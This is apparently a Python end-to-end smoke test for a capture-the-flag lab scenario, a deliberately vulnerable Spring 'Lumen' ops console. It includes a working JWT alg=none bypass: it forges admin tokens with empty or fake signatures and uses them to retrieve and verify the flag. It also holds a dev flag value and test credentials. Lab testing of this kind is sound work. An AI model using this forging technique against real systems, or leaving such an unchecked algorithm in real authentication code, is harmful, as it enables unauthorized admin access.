#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 13（auth-jwt-java-spring）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查
  2. 首页为浅色「Lumen 运维控制台 / 登录」页面，不含题面、Hint、Flag 或 /verify 入口
  3. 健康检查与页面不直接泄露 flag；前端仅用 textContent 渲染，不含 HTML 注入汇点
  4. /api/** 未携带令牌统一 401；错误口令 / 空字段登录被拒绝；admin 随机口令无法登录
  5. 演示账号 ops 登录成功，签发 HS256 JWT；/api/auth/me 返回 ops(uid=2, USER)
  6. 正常令牌可访问 /api/overview；访问 /api/admin/flag 返回 403
  7. 篡改 payload 但保留原签名的 HS256 令牌被拒绝（401）
  8. 真实攻击：把 alg 改为 none（或大小写变体）、签名段留空 / 伪造，payload 中 role 改为 ADMIN、
     uid=1、sub=admin → 验签被跳过 → /api/auth/me 采信声明、/api/admin/flag 返回 flag
  9. /verify 负例与正例；提取到的 flag 与调度器注入值一致
 10. Flag 文件不可经 HTTP 静态资源获取

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:18013 \
      --expected-flag "flag{dev_auth_jwt_java_spring_2026}"

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import base64
import copy
import json
import re
import sys
import urllib.error
import urllib.request
from typing import Any

FLAG_PATTERN = re.compile(r"flag\{[^{}\r\n]+\}")


def b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def b64url_decode(segment: str) -> bytes:
    padded = segment + "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode(padded.encode("ascii"))


def decode_jwt_part(token: str, index: int) -> dict[str, Any]:
    parts = token.split(".")
    try:
        value = json.loads(b64url_decode(parts[index]).decode("utf-8"))
    except Exception:
        return {}
    return value if isinstance(value, dict) else {}


def forge_none_token(token: str, alg_value: str, signature: str = "") -> str:
    """保留 ops 合法令牌的 payload 并改成管理员声明，header.alg 改为指定值，签名段留空/伪造。"""
    parts = token.split(".")
    payload = decode_jwt_part(token, 1)
    forged = copy.deepcopy(payload)
    forged["sub"] = "admin"
    forged["role"] = "ADMIN"
    forged["uid"] = 1
    header = {"alg": alg_value, "typ": "JWT"}
    header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    payload_b64 = b64url_encode(json.dumps(forged, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
    return f"{header_b64}.{payload_b64}.{signature}"


def tamper_payload_keep_signature(token: str) -> str:
    """保留原 header 与签名，只把 payload 改成管理员声明（HS256 签名不再匹配）。"""
    parts = token.split(".")
    payload = decode_jwt_part(token, 1)
    payload["sub"] = "admin"
    payload["role"] = "ADMIN"
    payload["uid"] = 1
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
    return f"{parts[0]}.{payload_b64}.{parts[2]}"


def call(
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str]:
    """返回 (status, headers, body_text)，4xx/5xx 不抛异常。"""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return resp.status, resp_headers, body
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body


def json_post(url: str, payload: Any, headers: dict[str, str] | None = None) -> tuple[int, dict[str, str], str]:
    merged = {"Content-Type": "application/json; charset=utf-8", "Accept": "application/json"}
    if headers:
        merged.update(headers)
    return call("POST", url, data=json.dumps(payload, ensure_ascii=False).encode("utf-8"), headers=merged)


def get_json(url: str, token: str | None = None) -> tuple[int, dict[str, str], str]:
    headers = {"Accept": "application/json"}
    if token is not None:
        headers["Authorization"] = f"Bearer {token}"
    return call("GET", url, headers=headers)


def parse_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (json.JSONDecodeError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="auth-jwt-java-spring end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:8080", help="靶场实例访问地址")
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 flag（调度器注入值）；不填则仅按 flag{...} 格式与 /verify 结果验证",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    expected = args.expected_flag
    c = Checker()

    print(f"=== auth-jwt-java-spring smoke test | base={base} ===")

    # 1. 健康检查
    status, _, health_body = call("GET", f"{base}/healthz")
    health = parse_json(health_body)
    c.check(
        "healthz returns 200 UP with service=lumen-ops",
        status == 200 and health.get("status") == "UP" and health.get("service") == "lumen-ops",
        f"HTTP {status} {health_body.strip()}",
    )

    # 2. 首页与界面约束
    status, _, home = call("GET", f"{base}/")
    c.check(
        "home page renders the light Lumen sign-in UI",
        status == 200
        and "Lumen 运维控制台" in home
        and "登录运维控制台" in home
        and 'id="loginForm"' in home
        and 'id="username"' in home
        and 'id="password"' in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    c.check(
        "home page contains no challenge hints, verify endpoint or flag form",
        all(
            token not in home
            for token in ("漏洞", "题目", "Hint", "提交 Flag", "flag{", "/verify", "分值", "alg=none", "验签")
        ),
        "only brand and sign-in form are rendered",
    )
    status, _, console_html = call("GET", f"{base}/console")
    c.check(
        "console page is served as a static shell without embedded secrets",
        status == 200
        and "值班控制台" in console_html
        and 'id="tokenHeader"' in console_html
        and 'id="adminCard" hidden' in console_html
        and "flag{" not in console_html
        and all(token not in console_html for token in ("漏洞", "题目", "Hint", "提交 Flag", "/verify", "分值", "alg=none")),
        f"HTTP {status} bytes={len(console_html.encode('utf-8'))}",
    )
    c.check(
        "health, home and console pages do not directly leak the flag",
        all("flag{" not in text for text in (health_body, home, console_html))
        and (not expected or all(expected not in text for text in (health_body, home, console_html))),
        "no flag value in /healthz, / or /console",
    )

    status, _, app_js = call("GET", f"{base}/static/app.js")
    c.check(
        "front-end renders server data with textContent and has no HTML injection sink",
        status == 200
        and "textContent" in app_js
        and "innerHTML" not in app_js
        and "insertAdjacentHTML" not in app_js
        and "outerHTML" not in app_js
        and "document.write" not in app_js
        and "eval(" not in app_js,
        f"HTTP {status} bytes={len(app_js)}",
    )
    status, headers, _ = call("GET", f"{base}/static/style.css")
    c.check(
        "light-theme stylesheet is served with the expected content type",
        status == 200 and "text/css" in headers.get("content-type", ""),
        f"HTTP {status} Content-Type={headers.get('content-type', '')}",
    )

    # 3. 未携带令牌 / 无效令牌访问 /api/**
    token_headers = {"Accept": "application/json"}
    for path in ("/api/auth/me", "/api/overview", "/api/admin/flag"):
        status, _, body = call("GET", f"{base}{path}", headers=token_headers)
        c.check(
            f"unauthenticated GET {path} returns 401 and leaks nothing",
            status == 401 and "flag{" not in body,
            f"HTTP {status} {body.strip()[:80]}",
        )
    for label, bad_header in (
        ("malformed bearer token", "Bearer not.a.jwt"),
        ("wrong scheme", "Basic b3BzOm9wczEyMzQ1Ng=="),
    ):
        status, _, body = call("GET", f"{base}/api/auth/me", headers={"Authorization": bad_header, "Accept": "application/json"})
        c.check(
            f"{label} is rejected with 401",
            status == 401 and "flag{" not in body,
            f"HTTP {status} {body.strip()[:80]}",
        )

    # 4. 登录接口
    status, _, body = json_post(f"{base}/api/auth/login", {"username": "ops", "password": "wrong-password"})
    c.check("wrong password is rejected with 401", status == 401, f"HTTP {status} {body.strip()[:80]}")

    status, _, body = json_post(f"{base}/api/auth/login", {"username": "admin", "password": "wrong-password"})
    c.check(
        "admin account has a random discarded password and cannot sign in",
        status == 401 and "flag{" not in body,
        f"HTTP {status} {body.strip()[:80]}",
    )

    status, _, body = json_post(f"{base}/api/auth/login", {"username": "ops"})
    c.check("login without password is rejected with 400", status == 400, f"HTTP {status} {body.strip()[:80]}")

    status, _, body = json_post(f"{base}/api/auth/login", {"username": "ops", "password": "ops123456"})
    login = parse_json(body)
    token = login.get("token", "") if isinstance(login.get("token"), str) else ""
    user = login.get("user", {}) if isinstance(login.get("user"), dict) else {}
    c.check(
        "demo account ops signs in and receives a Bearer JWT",
        status == 200
        and login.get("tokenType") == "Bearer"
        and login.get("expiresInSeconds") == 28800
        and user.get("uid") == 2
        and user.get("username") == "ops"
        and user.get("role") == "USER"
        and token.count(".") == 2,
        f"HTTP {status} tokenType={login.get('tokenType')} expiresIn={login.get('expiresInSeconds')} user={user}",
    )
    header_claims = decode_jwt_part(token, 0)
    payload_claims = decode_jwt_part(token, 1)
    c.check(
        "issued token uses HS256 with non-empty signature and USER claims",
        header_claims.get("alg") == "HS256"
        and bool(token.split(".")[2])
        and payload_claims.get("sub") == "ops"
        and payload_claims.get("role") == "USER"
        and payload_claims.get("uid") == 2
        and isinstance(payload_claims.get("exp"), int),
        f"header={header_claims} payload={payload_claims}",
    )

    # 5. 正常令牌访问业务接口
    status, _, body = get_json(f"{base}/api/auth/me", token)
    me = parse_json(body).get("user", {}) if isinstance(parse_json(body).get("user"), dict) else {}
    c.check(
        "/api/auth/me reports ops as USER uid=2",
        status == 200 and me.get("username") == "ops" and me.get("role") == "USER" and me.get("uid") == 2,
        f"HTTP {status} {body.strip()[:120]}",
    )

    status, _, body = get_json(f"{base}/api/overview", token)
    overview = parse_json(body)
    c.check(
        "signed-in ops can load the on-call overview (services + alerts)",
        status == 200
        and isinstance(overview.get("services"), list)
        and isinstance(overview.get("alerts"), list)
        and len(overview.get("services", [])) == 3
        and len(overview.get("alerts", [])) == 3
        and "flag{" not in body,
        f"HTTP {status} services={len(overview.get('services', []))} alerts={len(overview.get('alerts', []))}",
    )

    status, _, body = get_json(f"{base}/api/admin/flag", token)
    c.check(
        "ops (USER) token is denied on /api/admin/flag with 403",
        status == 403 and "flag{" not in body,
        f"HTTP {status} {body.strip()[:80]}",
    )

    # 6. 篡改 payload 但保留原签名 → 必须被拒绝
    tampered = tamper_payload_keep_signature(token)
    status, _, body = get_json(f"{base}/api/admin/flag", tampered)
    c.check(
        "HS256 token with tampered payload (role=ADMIN) but original signature is rejected with 401",
        status == 401 and "flag{" not in body,
        f"HTTP {status} {body.strip()[:80]}",
    )

    # 7. 真实攻击：alg=none 验签绕过
    variants = (
        ("alg=none literal with empty signature", forge_none_token(token, "none", ""), "none"),
        ("alg=None mixed-case with empty signature", forge_none_token(token, "None", ""), "None"),
        ("alg=NONE upper-case with forged signature", forge_none_token(token, "NONE", "Zm9yZ2Vk"), "NONE"),
    )
    extracted_flag = ""
    for name, forged, _alg in variants:
        status, _, body = get_json(f"{base}/api/admin/flag", forged)
        data = parse_json(body)
        flag_value = data.get("flag", "") if isinstance(data.get("flag"), str) else ""
        match = FLAG_PATTERN.search(flag_value)
        ok = status == 200 and bool(match)
        c.check(
            f"{name}: /api/admin/flag returns 200 with the flag",
            ok,
            f"HTTP {status} body={body.strip()[:120]}",
        )
        if ok and not extracted_flag:
            extracted_flag = match.group(0)

    forged_me_token = forge_none_token(token, "none", "")
    status, _, body = get_json(f"{base}/api/auth/me", forged_me_token)
    forged_me = parse_json(body).get("user", {}) if isinstance(parse_json(body).get("user"), dict) else {}
    c.check(
        "forged alg=none token is trusted by /api/auth/me as admin / ADMIN / uid=1",
        status == 200 and forged_me.get("username") == "admin" and forged_me.get("role") == "ADMIN" and forged_me.get("uid") == 1,
        f"HTTP {status} {body.strip()[:120]}",
    )

    # 8. /verify
    for name, payload in (
        ("/verify rejects wrong flag", {"flag": "flag{definitely_wrong}"}),
        ("/verify rejects missing flag field", {"not_flag": "x"}),
        ("/verify rejects empty flag", {"flag": ""}),
        ("/verify rejects non-string flag", {"flag": 12345}),
    ):
        status, _, body = json_post(f"{base}/verify", payload)
        c.check(
            name,
            status == 200 and parse_json(body).get("passed") is False,
            f"HTTP {status} {body.strip()}",
        )
    status, _, body = json_post(f"{base}/verify", {"flag": extracted_flag})
    c.check(
        "/verify accepts the flag read through the alg=none forged token",
        status == 200 and parse_json(body).get("passed") is True and extracted_flag != "",
        f"HTTP {status} {body.strip()} | flag={extracted_flag}",
    )
    if expected:
        c.check(
            "flag extracted through the forged token equals the expected injected flag",
            extracted_flag == expected,
            f"expected={expected} extracted={extracted_flag}",
        )
    else:
        c.check(
            "flag extracted through the forged token matches the flag{...} format",
            bool(FLAG_PATTERN.fullmatch(extracted_flag)),
            f"extracted={extracted_flag}",
        )

    # 9. Flag 文件不能经 HTTP 静态资源直接获取
    static_checks = []
    for path in ("/flag", "/flag.txt", "/app/flag.txt", "/application.yml"):
        status, _, body = call("GET", f"{base}{path}")
        static_checks.append((path, status, "flag{" not in body and expected not in body))
    c.check(
        "flag files and configuration are not publicly served over HTTP",
        all(status in (401, 403, 404) and clean for _, status, clean in static_checks),
        ", ".join(f"{path}={status}" for path, status, _ in static_checks),
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())